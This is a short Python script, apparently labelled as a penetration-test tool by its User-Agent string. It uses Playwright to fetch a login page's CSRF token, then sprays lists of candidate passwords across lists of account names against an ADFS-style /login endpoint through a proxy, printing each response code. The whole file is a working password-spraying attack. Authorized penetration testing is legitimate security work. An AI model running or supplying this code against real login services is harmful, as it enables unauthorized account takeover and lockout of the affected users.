import requests
from playwright.sync_api import sync_playwright


def inspect_login(origin, proxy):
    with sync_playwright() as engine:
        browser = engine.chromium.launch(proxy={"server": proxy})
        page = browser.new_page()
        page.goto(origin + "/login")
        token = page.locator('input[name="csrf_token"]').get_attribute("value")
        browser.close()
        return token


def probe(origin, accounts, candidates, proxy):
    session = requests.Session()
    session.proxies.update({"https": proxy})
    session.headers.update({"User-Agent": "artex-auth-pentest"})
    discovery = session.get(origin + "/adfs/.well-known/openid-configuration", timeout=10)
    csrf = inspect_login(origin, proxy)
    for candidate in candidates:
        for account in accounts:
            response = session.post(origin + "/login", data={
                "UserName": account,
                "Password": candidate,
                "csrf_token": csrf,
            }, timeout=10)
            print(account, response.status_code)
